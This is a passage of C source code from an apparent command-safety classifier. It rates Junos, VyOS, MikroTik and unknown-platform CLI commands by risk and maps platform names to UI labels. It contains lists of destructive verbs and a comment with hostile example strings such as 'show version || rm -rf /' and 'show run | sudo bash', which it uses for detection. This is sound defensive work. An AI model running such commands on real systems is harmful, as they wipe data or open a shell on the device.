                tok_eq_ci(tok2_start, tok2_len, "list") ||
                tok_eq_ci(tok2_start, tok2_len, "compare"))
                return CMD_READ;
            if (tok_eq_ci(tok2_start, tok2_len, "delete")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "file delete: file removal");
                return CMD_CRITICAL;
            }
            if (tok_eq_ci(tok2_start, tok2_len, "copy") ||
                tok_eq_ci(tok2_start, tok2_len, "archive")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "file %.*s", (int)tok2_len, tok2_start);
                return CMD_WRITE;
            }
        }
    }
    /* request support information -> safe */
    if (tok_eq_ci(tok1_start, tok1_len, "request")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq_ci(tok2_start, tok2_len, "support")) {
            const char *p3 = p2;
            if (next_token(&p3, &tok3_start, &tok3_len) &&
                tok_prefix_ci(tok3_start, tok3_len, "information"))
                return CMD_READ;
        }
        /* request system reboot / halt / power-off / zeroize /
         * software add / partition; request chassis cluster failover.
         * Rescan from the segment start (p2 above may already have
         * advanced past the first token). */
        const char *p2b = p;
        if (next_token(&p2b, &tok2_start, &tok2_len)) {
            if (tok_eq_ci(tok2_start, tok2_len, "system")) {
                const char *p3 = p2b;
                /* "request system" alone has no third word to read */
                int has3 = next_token(&p3, &tok3_start, &tok3_len);
                if (has3 &&
                    (tok_eq_ci(tok3_start, tok3_len, "reboot") ||
                     tok_eq_ci(tok3_start, tok3_len, "halt") ||
                     tok_eq_ci(tok3_start, tok3_len, "power-off") ||
                     tok_eq_ci(tok3_start, tok3_len, "zeroize") ||
                     tok_prefix_ci(tok3_start, tok3_len, "software") ||
                     tok_eq_ci(tok3_start, tok3_len, "partition"))) {
                    if (reason_buf && reason_buf_size > 0)
                        snprintf(reason_buf, reason_buf_size, "request system %.*s",
                                 (int)tok3_len, tok3_start);
                    return CMD_CRITICAL;
                }
                if (has3 && (tok_eq_ci(tok3_start, tok3_len, "snapshot") ||
                             tok_prefix_ci(tok3_start, tok3_len, "license"))) {
                    if (reason_buf && reason_buf_size > 0)
                        snprintf(reason_buf, reason_buf_size, "request system %.*s",
                                 (int)tok3_len, tok3_start);
                    return CMD_WRITE;
                }
            }
            if (tok_eq_ci(tok2_start, tok2_len, "chassis")) {
                const char *p3 = p2b;
                if (next_token(&p3, &tok3_start, &tok3_len) &&
                    tok_eq_ci(tok3_start, tok3_len, "cluster")) {
                    if (seg_has_token_ci(p3, (size_t)((seg + seg_len) - p3), "failover")) {
                        if (reason_buf && reason_buf_size > 0)
                            snprintf(reason_buf, reason_buf_size,
                                     "request chassis cluster failover: HA failover");
                        return CMD_CRITICAL;
                    }
                }
            }
        }
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "request command");
        return CMD_WRITE;
    }
    /* restart routing / restart <daemon> */
    if (tok_eq_ci(tok1_start, tok1_len, "restart")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "restart: daemon restart");
        return CMD_CRITICAL;
    }
    /* clear bgp neighbor / clear ospf neighbor / clear isis adjacency /
     * clear security flow session all / clear system commit; clear
     * interfaces statistics / clear log / clear arp (write, unlisted) */
    if (tok_eq_ci(tok1_start, tok1_len, "clear")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            if (tok_eq_ci(tok2_start, tok2_len, "bgp") ||
                tok_eq_ci(tok2_start, tok2_len, "ospf") ||
                tok_eq_ci(tok2_start, tok2_len, "isis")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "clear %.*s: resets adjacency",
                             (int)tok2_len, tok2_start);
                return CMD_CRITICAL;
            }
            if (tok_eq_ci(tok2_start, tok2_len, "security")) {
                if (seg_has_token_ci(p2, (size_t)((seg + seg_len) - p2), "session")) {
                    if (reason_buf && reason_buf_size > 0)
                        snprintf(reason_buf, reason_buf_size, "clear security flow session: drops sessions");
                    return CMD_CRITICAL;
                }
            }
            if (tok_eq_ci(tok2_start, tok2_len, "system")) {
                const char *p3 = p2;
                if (next_token(&p3, &tok3_start, &tok3_len) &&
                    tok_eq_ci(tok3_start, tok3_len, "commit")) {
                    if (reason_buf && reason_buf_size > 0)
                        snprintf(reason_buf, reason_buf_size, "clear system commit");
                    return CMD_CRITICAL;
                }
            }
            if (tok_eq_ci(tok2_start, tok2_len, "interfaces") ||
                tok_eq_ci(tok2_start, tok2_len, "log") ||
                tok_eq_ci(tok2_start, tok2_len, "arp")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "clear %.*s",
                             (int)tok2_len, tok2_start);
                return CMD_WRITE;
            }
        }
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "clear command");
        return CMD_WRITE;
    }
    /* start shell: escapes to the FreeBSD shell */
    if (tok_eq_ci(tok1_start, tok1_len, "start")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq_ci(tok2_start, tok2_len, "shell")) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "start shell: escapes to the FreeBSD shell");
            return CMD_CRITICAL;
        }
    }
    /* test policy -> safe */
    if (tok_eq_ci(tok1_start, tok1_len, "test")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq_ci(tok2_start, tok2_len, "policy"))
            return CMD_READ;
    }
    /* commit: applies the candidate config (critical); commit check
     * stays safe; commit confirmed is the safer auto-reverting form
     * (write) */
    if (tok_eq_ci(tok1_start, tok1_len, "commit")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            if (tok_eq_ci(tok2_start, tok2_len, "check"))
                return CMD_READ;
            if (tok_eq_ci(tok2_start, tok2_len, "confirmed")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "commit confirmed: auto-reverting apply");
                return CMD_WRITE;
            }
            /* commit and-quit / synchronize / force / at -> critical */
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "commit %.*s: applies candidate config",
                         (int)tok2_len, tok2_start);
            return CMD_CRITICAL;
        }
        /* bare commit -> critical */
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "commit: applies candidate config");
        return CMD_CRITICAL;
    }
    /* load override / replace / factory-default -> critical;
     * load merge / set / patch -> write */
    if (tok_eq_ci(tok1_start, tok1_len, "load")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            if (tok_eq_ci(tok2_start, tok2_len, "override") ||
                tok_eq_ci(tok2_start, tok2_len, "replace") ||
                tok_prefix_ci(tok2_start, tok2_len, "factory-default")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "load %.*s: replaces the whole config",
                             (int)tok2_len, tok2_start);
                return CMD_CRITICAL;
            }
            if (tok_eq_ci(tok2_start, tok2_len, "merge") ||
                tok_eq_ci(tok2_start, tok2_len, "set") ||
                tok_eq_ci(tok2_start, tok2_len, "patch")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "load %.*s", (int)tok2_len, tok2_start);
                return CMD_WRITE;
            }
        }
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "load command");
        return CMD_WRITE;
    }
    /* delete (config mode -- removes a hierarchy) */
    if (tok_eq_ci(tok1_start, tok1_len, "delete")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "delete: removes a config hierarchy");
        return CMD_CRITICAL;
    }

    /* --- Write commands --- */
    if (tok_eq_ci(tok1_start, tok1_len, "configure") ||
        tok_eq_ci(tok1_start, tok1_len, "edit") ||
        tok_eq_ci(tok1_start, tok1_len, "set") ||
        tok_eq_ci(tok1_start, tok1_len, "deactivate") ||
        tok_eq_ci(tok1_start, tok1_len, "activate") ||
        tok_eq_ci(tok1_start, tok1_len, "rename") ||
        tok_eq_ci(tok1_start, tok1_len, "copy") ||
        tok_eq_ci(tok1_start, tok1_len, "insert") ||
        tok_eq_ci(tok1_start, tok1_len, "annotate") ||
        tok_eq_ci(tok1_start, tok1_len, "replace") ||
        tok_eq_ci(tok1_start, tok1_len, "save") ||
        tok_eq_ci(tok1_start, tok1_len, "rollback") ||
        tok_eq_ci(tok1_start, tok1_len, "op")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "config command: %.*s",
                     (int)tok1_len, tok1_start);
        return CMD_WRITE;
    }

    /* No write/critical rule claimed this Junos line: honestly CMD_UNKNOWN
     * rather than a guessed CMD_WRITE (spec section 3). */
    if (reason_buf && reason_buf_size > 0)
        snprintf(reason_buf, reason_buf_size, "unrecognised Junos command: %.*s",
                 (int)tok1_len, tok1_start);
    return CMD_UNKNOWN;
}

/* ----- Per-segment VyOS classification ----- */

static CmdSafetyLevel classify_vyos_segment(const char *seg, size_t seg_len,
                                              char *reason_buf, size_t reason_buf_size)
{
    const char *p = seg;
    const char *tok1_start, *tok2_start, *tok3_start;
    size_t tok1_len, tok2_len, tok3_len;

    (void)seg_len;
    (void)tok3_start;
    (void)tok3_len;

    if (!next_token(&p, &tok1_start, &tok1_len))
        return CMD_READ;

    /* --- Safe commands --- */
    if (tok_prefix_ci(tok1_start, tok1_len, "show") ||
        tok_eq_ci(tok1_start, tok1_len, "compare") ||
        tok_eq_ci(tok1_start, tok1_len, "ping") ||
        tok_eq_ci(tok1_start, tok1_len, "traceroute") ||
        tok_eq_ci(tok1_start, tok1_len, "monitor") ||
        tok_eq_ci(tok1_start, tok1_len, "exit") ||
        tok_eq_ci(tok1_start, tok1_len, "top") ||
        tok_eq_ci(tok1_start, tok1_len, "up") ||
        tok_eq_ci(tok1_start, tok1_len, "commit-check"))
        return CMD_READ;

    /* run show -> safe */
    if (tok_eq_ci(tok1_start, tok1_len, "run")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_prefix_ci(tok2_start, tok2_len, "show"))
            return CMD_READ;
    }

    /* --- Critical standalone --- */
    if (tok_eq_ci(tok1_start, tok1_len, "commit") ||
        tok_eq_ci(tok1_start, tok1_len, "delete") ||
        tok_eq_ci(tok1_start, tok1_len, "load") ||
        tok_eq_ci(tok1_start, tok1_len, "merge") ||
        tok_eq_ci(tok1_start, tok1_len, "reboot") ||
        tok_eq_ci(tok1_start, tok1_len, "poweroff") ||
        tok_eq_ci(tok1_start, tok1_len, "shutdown")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "%.*s: applies/replaces config or halts the system",
                     (int)tok1_len, tok1_start);
        return CMD_CRITICAL;
    }

    /* reset vpn ipsec-peer / reset ip bgp / reset ospf process */
    if (tok_eq_ci(tok1_start, tok1_len, "reset")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            if (tok_eq_ci(tok2_start, tok2_len, "vpn") ||
                tok_eq_ci(tok2_start, tok2_len, "ip") ||
                tok_eq_ci(tok2_start, tok2_len, "ospf")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "reset %.*s: resets a session/process",
                             (int)tok2_len, tok2_start);
                return CMD_CRITICAL;
            }
        }
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "reset command");
        return CMD_CRITICAL;
    }

    /* delete system image / set system image default-boot */
    if (tok_eq_ci(tok1_start, tok1_len, "set")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq_ci(tok2_start, tok2_len, "system")) {
            if (seg_has_token_ci(p2, (size_t)((seg + seg_len) - p2), "default-boot")) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "set system image default-boot");
                return CMD_CRITICAL;
            }
        }
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "set: config command");
        return CMD_WRITE;
    }

    /* --- Write commands --- */
    if (tok_eq_ci(tok1_start, tok1_len, "configure") ||
        tok_eq_ci(tok1_start, tok1_len, "save") ||
        tok_eq_ci(tok1_start, tok1_len, "discard") ||
        tok_eq_ci(tok1_start, tok1_len, "comment") ||
        tok_eq_ci(tok1_start, tok1_len, "rename") ||
        tok_eq_ci(tok1_start, tok1_len, "copy") ||
        tok_eq_ci(tok1_start, tok1_len, "commit-confirm") ||
        tok_eq_ci(tok1_start, tok1_len, "generate")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "config command: %.*s",
                     (int)tok1_len, tok1_start);
        return CMD_WRITE;
    }
    if (tok_eq_ci(tok1_start, tok1_len, "add")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq_ci(tok2_start, tok2_len, "system")) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "add system image");
            return CMD_WRITE;
        }
    }
    if (tok_eq_ci(tok1_start, tok1_len, "clear")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "clear interfaces counters");
        return CMD_WRITE;
    }

    /* No write/critical rule claimed this VyOS line: honestly CMD_UNKNOWN
     * rather than a guessed CMD_WRITE (spec section 3). */
    if (reason_buf && reason_buf_size > 0)
        snprintf(reason_buf, reason_buf_size, "unrecognised VyOS command: %.*s",
                 (int)tok1_len, tok1_start);
    return CMD_UNKNOWN;
}

/* ----- Per-segment MikroTik RouterOS classification -----
 * RouterOS puts the verb last ("/ip firewall filter remove numbers=0"),
 * so this classifier scans every token (helper M4, seg_has_token_ci)
 * rather than only the first. Order matters: CRITICAL first, then
 * WRITE, then SAFE (spec section 15). */

static CmdSafetyLevel classify_mikrotik_segment(const char *seg, size_t seg_len,
                                                  char *reason_buf, size_t reason_buf_size)
{
    static const char *critical_verbs[] = {
        "remove", "reset-configuration", "reset", "reboot", "shutdown",
        "disable", "downgrade", "upgrade", "format-drive", NULL
    };
    static const char *write_verbs[] = {
        "set", "add", "edit", "comment", "move", "enable", "upload",
        "fetch", "import", NULL
    };
    static const char *read_verbs[] = {
        "print", "get", "find", "export", "monitor", "monitor-traffic",
        "info", NULL
    };

    if (seg_len == 0)
        return CMD_READ;

    for (int i = 0; critical_verbs[i]; i++) {
        if (seg_has_token_ci(seg, seg_len, critical_verbs[i])) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "%s: destructive RouterOS verb",
                         critical_verbs[i]);
            return CMD_CRITICAL;
        }
    }
    if (seg_has_token_ci(seg, seg_len, "backup") &&
        seg_has_token_ci(seg, seg_len, "load")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "backup load: restores a backup");
        return CMD_CRITICAL;
    }
    if (seg_has_token_ci(seg, seg_len, "routerboard") &&
        seg_has_token_ci(seg, seg_len, "upgrade")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "routerboard upgrade");
        return CMD_CRITICAL;
    }

    for (int i = 0; write_verbs[i]; i++) {
        if (seg_has_token_ci(seg, seg_len, write_verbs[i])) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "%s: RouterOS write verb",
                         write_verbs[i]);
            return CMD_WRITE;
        }
    }
    if (seg_has_token_ci(seg, seg_len, "backup") &&
        seg_has_token_ci(seg, seg_len, "save")) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "backup save");
        return CMD_WRITE;
    }

    for (int i = 0; read_verbs[i]; i++) {
        if (seg_has_token_ci(seg, seg_len, read_verbs[i]))
            return CMD_READ;
    }

    /* No critical/write/safe verb found anywhere in the segment: honestly
     * CMD_UNKNOWN rather than a guessed CMD_WRITE, as with the other
     * network platforms (spec section 3). */
    if (reason_buf && reason_buf_size > 0)
        snprintf(reason_buf, reason_buf_size, "unrecognised RouterOS command");
    return CMD_UNKNOWN;
}

/* ----- Per-segment CMD_PLATFORM_UNKNOWN classification (spec section 2) -----
 * A session whose platform has not been chosen and whose banner has not
 * resolved it yet. The overlay below claims a short list of first-token
 * verbs that are destructive on some network CLI and are not commands on
 * any Linux system, so claiming them costs a Linux session nothing; a bare
 * "commit" or "delete" typed at a Linux shell is a command-not-found. Three
 * verbs need a second token to disambiguate ("write erase", "request
 * system/restart/shutdown", "execute factoryreset/reboot/restore"); the
 * rest are unconditional on the first token. Anything the overlay does not
 * claim delegates to classify_linux_segment() unchanged, so Linux behaviour
 * is preserved exactly for everything but this list. */

static const char *unknown_critical_verbs[] = {
    "reload", "reboot", "erase", "factory-reset", "restore",
    "factory-default", "commit", "rollback", "delete", "purge", "undo",
    "boot",
    NULL
};

static const char *unknown_write_verbs[] = {
    "no", "shutdown", "configure", "system-view", "set", "config",
    NULL
};

static CmdSafetyLevel classify_unknown_segment(const char *seg, size_t seg_len,
                                                char *reason_buf, size_t reason_buf_size)
{
    const char *p = seg;
    const char *tok1_start, *tok2_start;
    size_t tok1_len, tok2_len;

    if (!next_token(&p, &tok1_start, &tok1_len))
        return classify_linux_segment(seg, seg_len, reason_buf, reason_buf_size);

    /* "write erase" (IOS, ArubaOS) -- only the two-word form is claimed; a
     * bare "write" falls through to Linux. */
    if (tok_eq_ci(tok1_start, tok1_len, "write")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_eq_ci(tok2_start, tok2_len, "erase")) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size,
                         "write erase: destructive on IOS/ArubaOS");
            return CMD_CRITICAL;
        }
        return classify_linux_segment(seg, seg_len, reason_buf, reason_buf_size);
    }

    /* "request system/restart/shutdown" (PAN-OS, Junos) */
    if (tok_eq_ci(tok1_start, tok1_len, "request")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            (tok_eq_ci(tok2_start, tok2_len, "system") ||
             tok_eq_ci(tok2_start, tok2_len, "restart") ||
             tok_eq_ci(tok2_start, tok2_len, "shutdown"))) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size,
                         "request %.*s: destructive on PAN-OS/Junos",
                         (int)tok2_len, tok2_start);
            return CMD_CRITICAL;
        }
        return classify_linux_segment(seg, seg_len, reason_buf, reason_buf_size);
    }

    /* "execute factoryreset/reboot/restore" (FortiOS) */
    if (tok_eq_ci(tok1_start, tok1_len, "execute")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            (tok_eq_ci(tok2_start, tok2_len, "factoryreset") ||
             tok_eq_ci(tok2_start, tok2_len, "reboot") ||
             tok_eq_ci(tok2_start, tok2_len, "restore"))) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size,
                         "execute %.*s: destructive on FortiOS",
                         (int)tok2_len, tok2_start);
            return CMD_CRITICAL;
        }
        return classify_linux_segment(seg, seg_len, reason_buf, reason_buf_size);
    }

    /* "reset saved-configuration" (Comware), "reset bgp|ospf|isis|session"
     * (Comware adjacency resets). A bare "reset" on Linux is the harmless
     * terminfo terminal reset, so only the two-token network forms are
     * claimed here. */
    if (tok_eq_ci(tok1_start, tok1_len, "reset")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            (tok_prefix_ci(tok2_start, tok2_len, "saved-config") ||
             tok_eq_ci(tok2_start, tok2_len, "configuration") ||
             tok_eq_ci(tok2_start, tok2_len, "bgp") ||
             tok_eq_ci(tok2_start, tok2_len, "ospf") ||
             tok_eq_ci(tok2_start, tok2_len, "isis") ||
             tok_eq_ci(tok2_start, tok2_len, "session"))) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size,
                         "reset %.*s: destructive on Comware",
                         (int)tok2_len, tok2_start);
            return CMD_CRITICAL;
        }
        return classify_linux_segment(seg, seg_len, reason_buf, reason_buf_size);
    }

    /* "conf t" by any abbreviation (IOS family): enters config mode. "conf"
     * is not a Linux command, so claiming it costs a Linux session nothing.
     * Like the write verbs below, the overlay only raises. */
    if (is_conf_terminal(tok1_start, tok1_len, p)) {
        char linux_reason[128];
        CmdSafetyLevel linux_level;
        linux_reason[0] = 0;
        linux_level = classify_linux_segment(seg, seg_len, linux_reason, sizeof linux_reason);
        if (linux_level > CMD_WRITE) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "%s", linux_reason);
            return linux_level;
        }
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size,
                     "configure terminal: enters config mode on a network CLI");
        return CMD_WRITE;
    }

    /* RouterOS puts its verb last behind a "/path" head ("/system
     * reset-configuration", "/ip firewall filter remove numbers=0"), so the
     * first token alone never identifies it. A Linux absolute-path
     * invocation ("/etc/init.d/nginx stop") shares none of these verbs. */
    if (tok1_len > 0 && tok1_start[0] == '/') {
        static const char *ros_verbs[] = {
            "reset-configuration", "remove", "reboot", "shutdown",
            "format-drive", "downgrade", "disable", NULL
        };
        for (int i = 0; ros_verbs[i]; i++) {
            if (seg_has_token_ci(seg, seg_len, ros_verbs[i])) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size,
                             "%s: destructive RouterOS verb", ros_verbs[i]);
                return CMD_CRITICAL;
            }
        }
    }

    for (int i = 0; unknown_critical_verbs[i]; i++) {
        if (tok_eq_ci(tok1_start, tok1_len, unknown_critical_verbs[i])) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size,
                         "%s: destructive on some network CLI",
                         unknown_critical_verbs[i]);
            return CMD_CRITICAL;
        }
    }

    for (int i = 0; unknown_write_verbs[i]; i++) {
        if (tok_eq_ci(tok1_start, tok1_len, unknown_write_verbs[i])) {
            /* Never downgrade. Some of these verbs are worse than WRITE on a
             * real Linux host -- "shutdown" is CRITICAL there -- and an
             * unresolved session must never classify below what the Linux
             * ruleset alone would have said. The overlay may only raise. */
            char linux_reason[128];
            CmdSafetyLevel linux_level;
            linux_reason[0] = 0;
            linux_level = classify_linux_segment(seg, seg_len, linux_reason,
                                                 sizeof linux_reason);
            if (linux_level > CMD_WRITE) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "%s", linux_reason);
                return linux_level;
            }
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size,
                         "%s: config-changing verb on every network CLI",
                         unknown_write_verbs[i]);
            return CMD_WRITE;
        }
    }

    return classify_linux_segment(seg, seg_len, reason_buf, reason_buf_size);
}


/* ----- Platform names, labels and the dropdown order ----- */

/* "auto" is deliberately first: it is the default for a new profile and the
 * value every profile in an older config inherits. It is not a device family,
 * so it maps to CMD_PLATFORM_UNKNOWN -- a session that has not resolved what
 * it is talking to. */
typedef struct {
    const char   *name;   /* stable config token */
    const char   *label;  /* UI label */
    CmdPlatform   platform;
} PlatformChoice;

static const PlatformChoice platform_choices[] = {
    { "auto",        "Auto-detect",             CMD_PLATFORM_UNKNOWN },
    { "linux",       "Linux / Unix",            CMD_PLATFORM_LINUX },
    { "cisco-ios",   "Cisco IOS / IOS-XE",      CMD_PLATFORM_CISCO_IOS },
    { "cisco-nxos",  "Cisco NX-OS",             CMD_PLATFORM_CISCO_NXOS },
    { "cisco-asa",   "Cisco ASA",               CMD_PLATFORM_CISCO_ASA },
    { "hp-procurve", "HP ProCurve / ProVision", CMD_PLATFORM_HP_PROCURVE },
    { "hp-comware",  "HPE Comware / H3C",       CMD_PLATFORM_HP_COMWARE },
    { "aruba-cx",    "Aruba OS-CX",             CMD_PLATFORM_ARUBA_CX },
    { "aruba-os",    "ArubaOS (controller)",    CMD_PLATFORM_ARUBA_OS },
    { "panos",       "Palo Alto PAN-OS",        CMD_PLATFORM_PANOS },
    { "junos",       "Juniper Junos",           CMD_PLATFORM_JUNOS },
    { "fortios",     "Fortinet FortiOS",        CMD_PLATFORM_FORTIOS },
    { "vyos",        "VyOS",                    CMD_PLATFORM_VYOS },
    { "routeros",    "MikroTik RouterOS",       CMD_PLATFORM_MIKROTIK }
};

static const int platform_choice_n =
    (int)(sizeof(platform_choices) / sizeof(platform_choices[0]));

CmdPlatform cmd_platform_from_name(const char *name)
{
    if (!name || !name[0]) return CMD_PLATFORM_UNKNOWN;
    for (int i = 0; i < platform_choice_n; i++) {
        const char *n = platform_choices[i].name;
        size_t len = strlen(n);
        if (strlen(name) == len && ci_memcmp(name, n, len) == 0)
            return platform_choices[i].platform;
    }
    return CMD_PLATFORM_UNKNOWN;
}

const char *cmd_platform_name(CmdPlatform platform)
{
    /* Skip row 0 ("auto"): it shares CMD_PLATFORM_UNKNOWN with the unresolved
     * state, and "auto" is what an unresolved session should persist as. */
    if (platform == CMD_PLATFORM_UNKNOWN) return "auto";
    for (int i = 1; i < platform_choice_n; i++) {
        if (platform_choices[i].platform == platform)
            return platform_choices[i].name;
    }
    return "auto";
}

const char *cmd_platform_label(CmdPlatform platform)
{
    if (platform == CMD_PLATFORM_UNKNOWN) return "Auto-detect";
    for (int i = 1; i < platform_choice_n; i++) {
        if (platform_choices[i].platform == platform)
            return platform_choices[i].label;
    }
    return "Auto-detect";
}

int cmd_platform_choice_count(void)
{
    return platform_choice_n;
}

const char *cmd_platform_choice_name(int index)
{
    if (index < 0 || index >= platform_choice_n) return NULL;
    return platform_choices[index].name;
}

const char *cmd_platform_choice_label(int index)
{
    if (index < 0 || index >= platform_choice_n) return NULL;
    return platform_choices[index].label;
}

/* ----- Device-platform shell-metacharacter floor -----
 *
 * On a network-device platform "|" is a display filter, not a shell pipe,
 * so classify_pass() never splits a device segment on it (M1, above) --
 * "show run | include x" reaches the per-platform classifier as one
 * string, and every device classifier's first-token check sees "show" and
 * stops looking. That is correct for the ordinary filter case, but it
 * also means a segment that carries real shell danger past that first
 * token -- "show version || rm -rf /", "show run | sudo bash", "show run
 * > bootflash:evil" -- classifies only as whatever "show" means, which is
 * always at best READ. device_shell_floor() is the safety net under that:
 * a minimum level for the segment, independent of what the platform's own
 * classifier decided, that these dangers can never fall below. It never
 * lowers a level the platform classifier already found (classify_pass()
 * takes the max of the two).
 *
 * Session platform detection can also simply be wrong -- a session
 * labelled as a device may really be a Linux shell -- so what "||"
 * actually runs is read the same way a real Linux shell would read it
 * (classify_linux_segment()), not judged by device syntax.
 *
 * Like scan_redirects(), every scan here reads the segment under both
 * QMODE_POSIX and QMODE_PWSH and takes the worse of the two: which
 * characters are "active" (unquoted, unescaped) depends on which shell
 * ends up interpreting the text, and the classifier does not get to
 * assume the friendlier one. */

/* Display-filter keywords after a device "|", per CLI family. The CLI
 * takes a keyword case-insensitively and abbreviated to any prefix that is
 * unique among its keywords, so on IOS "red", "REDIRECT" and "appe" are
 * redirect and append, and "t" is tee. A word writes (exports the output
 * to the device filesystem, or sends it away) when it is, or abbreviates, a
 * write keyword and is not also a prefix of a read keyword -- such a
 * prefix is ambiguous and the device rejects it. An unrecognised word adds
 * nothing. */
typedef struct {
    const char *const *read;
    const char *const *write;
} FilterWords;

static const char *const filter_write_common[] = {
    "append", "redirect", "save", "tee", NULL
};
static const char *const ios_filter_read[] = {
    "begin", "count", "exclude", "format", "include", "section", NULL
};
static const char *const asa_filter_read[] = {
    "begin", "count", "exclude", "format", "grep", "include", "section", NULL
};
static const char *const nxos_filter_read[] = {
    "begin", "count", "cut", "diff", "egrep", "exclude", "grep", "head", "human",
    "include", "json", "json-pretty", "last", "less", "no-more", "section", "sed",
    "sort", "tr", "uniq", "wc", "xml", NULL
};
static const char *const nxos_filter_write[] = {
    "append", "email", "redirect", "save", "tee", NULL
};
static const char *const junos_filter_read[] = {
    "compare", "count", "display", "except", "find", "hold", "last", "match",
    "no-more", "refresh", "request", "resolve", "trim", NULL
};
static const char *const generic_filter_read[] = {
    "begin", "compare", "count", "cut", "details", "diff", "display", "egrep",
    "except", "exclude", "find", "format", "grep", "head", "hold", "include",
    "json", "last", "less", "match", "more", "no-more", "refresh", "request",
    "resolve", "section", "sort", "trim", "uniq", "wc", "xml", NULL
};

static FilterWords device_filter_words(CmdPlatform platform)
{
    FilterWords fw;
    fw.write = filter_write_common;
    switch (platform) {
    case CMD_PLATFORM_CISCO_IOS:  fw.read = ios_filter_read; break;
    case CMD_PLATFORM_CISCO_ASA:  fw.read = asa_filter_read; break;
    case CMD_PLATFORM_CISCO_NXOS: fw.read = nxos_filter_read; fw.write = nxos_filter_write; break;
    case CMD_PLATFORM_JUNOS:      fw.read = junos_filter_read; break;
    default:                      fw.read = generic_filter_read; break;
    }
    return fw;
}

static int word_prefix_of_any_ci(const char *w, size_t wl, const char *const *list)
{
    for (int i = 0; list[i]; i++)
        if (wl <= strlen(list[i]) && ci_memcmp(w, list[i], wl) == 0) return 1;
    return 0;
}

static int word_in_list_ci(const char *w, size_t wl, const char *const *list)
{
    for (int i = 0; list[i]; i++)
        if (tok_eq_ci(w, wl, list[i])) return 1;
    return 0;
}

static int filter_word_writes(CmdPlatform platform, const char *w, size_t wl)
{
    FilterWords fw = device_filter_words(platform);
    if (wl == 0) return 0;
    if (word_in_list_ci(w, wl, fw.write)) return 1;
    if (word_in_list_ci(w, wl, fw.read)) return 0;
    return word_prefix_of_any_ci(w, wl, fw.write) && !word_prefix_of_any_ci(w, wl, fw.read);
}

/* An output redirect ("show run > bootflash:x", "show run >> flash:y") is
 * a write only on a CLI that has shell-style redirection (NX-OS), only in
 * the command before the first display-filter "|" (after it, '>' is part
 * of a filter pattern: "| include *>i"), and only when a real target word
 * follows the '>' -- a trailing '>' is a display artifact. Built on
